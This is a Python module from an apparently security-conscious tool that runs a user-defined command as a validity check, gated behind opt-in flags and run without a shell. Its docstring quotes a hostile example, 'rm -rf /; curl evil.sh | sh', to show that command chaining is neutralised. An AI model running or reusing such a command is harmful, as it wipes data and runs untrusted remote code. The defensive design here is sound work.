"""The escape hatch: "valid while this command still exits 0".

This is the predicate that can hurt you, so read SECURITY.md before enabling it.

Three properties, all tested in ``tests/test_security_commands.py``:

1. **Off by default.** Without ``--allow-commands`` nothing runs; the predicate reports
   UNKNOWN, which surfaces as ``suspect``. A store you have never read cannot execute
   anything just because you ran ``validwhile check``.
2. **Imported records need a second, separate opt-in.** ``--allow-commands`` enables commands
   you wrote. Commands that arrived through ``validwhile import`` additionally require
   ``--allow-imported-commands``. Otherwise the moment you legitimately enabled commands for
   your own store, anybody who could hand you a JSONL file would own your machine.
3. **No shell, ever.** ``shell=False`` with an argv list; a string command is split with
   :func:`shlex.split`, so ``rm -rf /; curl evil.sh | sh`` is one weird argv, not a pipeline.

That is a mitigation, not a sandbox. An allowed command still runs with your privileges.
"""

from __future__ import annotations

import os
import shlex
import subprocess
from typing import Any

from ..models import Memory
from ..pathsafe import resolve_target
from .base import EvalContext, Predicate, PredicateResult, failed, passed, register, unknown

#: Trim captured output so a chatty command cannot bloat the store or the report.
MAX_CAPTURE = 2000


class CommandExitCode(Predicate):
    """Valid while ``command`` exits with ``expect_exit_code`` (default 0)."""

    type = "command_exit_code"
    summary = "A command still exits with the expected code (DISABLED unless --allow-commands)"
    required = ("command",)

    def evaluate(self, memory: Memory, ctx: EvalContext) -> PredicateResult:
        contract = memory.valid_while
        raw = contract.get("command")
        if isinstance(raw, str):
            try:
                argv = shlex.split(raw)
            except ValueError as exc:
                return unknown(f"command could not be parsed: {exc}")
        elif isinstance(raw, list) and all(isinstance(item, str) for item in raw):
            argv = list(raw)
        else:
            return unknown("contract command must be a string or a list of strings")
        if not argv:
            return unknown("contract command is empty")

        printable = shlex.join(argv)
        detail: dict[str, Any] = {"command": argv, "origin": memory.origin}

        if not ctx.allow_commands:
            return unknown(
                f"command predicates are disabled; re-run with --allow-commands to evaluate "
                f"`{printable}`",
                **detail,
            )
        if memory.origin == "imported" and not ctx.allow_imported_commands:
            return unknown(
                "this record was imported and command predicates from imported records need "
                "--allow-imported-commands as well (see SECURITY.md)",
                **detail,
            )

        cwd = ctx.repo_root
        declared_cwd = contract.get("cwd")
        if isinstance(declared_cwd, str) and declared_cwd:
            resolved, refusal = resolve_target(
                ctx.repo_root, declared_cwd, confine=memory.origin == "imported"
            )
            if resolved is None:
                return unknown(refusal or "cwd could not be resolved", **detail)
            cwd = resolved
        if not cwd.is_dir():
            return unknown(f"working directory {cwd} does not exist", **detail)

        expected = contract.get("expect_exit_code", 0)
        if not isinstance(expected, int) or isinstance(expected, bool):
            return unknown("expect_exit_code must be an integer", **detail)
        detail["expect_exit_code"] = expected

        try:
            completed = subprocess.run(  # noqa: S603 -- argv list, shell=False, gated above
                argv,
                cwd=str(cwd),
                capture_output=True,
                text=True,
                timeout=ctx.timeout,
                check=False,
                env=_child_env(),
            )
        except FileNotFoundError:
            return unknown(f"command not found: {argv[0]}", **detail)
        except PermissionError as exc:
            return unknown(f"cannot execute {argv[0]}: {exc}", **detail)
        except subprocess.TimeoutExpired:
            return unknown(f"`{printable}` timed out after {ctx.timeout}s", **detail)
        except OSError as exc:  # pragma: no cover -- platform-specific spawn failures
            return unknown(f"could not run `{printable}`: {exc}", **detail)

        detail["exit_code"] = completed.returncode
        detail["stdout"] = completed.stdout[:MAX_CAPTURE]
        detail["stderr"] = completed.stderr[:MAX_CAPTURE]
        if completed.returncode == expected:
            return passed(f"`{printable}` exited {expected}", **detail)
        return failed(f"`{printable}` exited {completed.returncode}, expected {expected}", **detail)


def _child_env() -> dict[str, str]:
    env = dict(os.environ)
    env["VALIDWHILE"] = "1"
    return env


register(CommandExitCode())
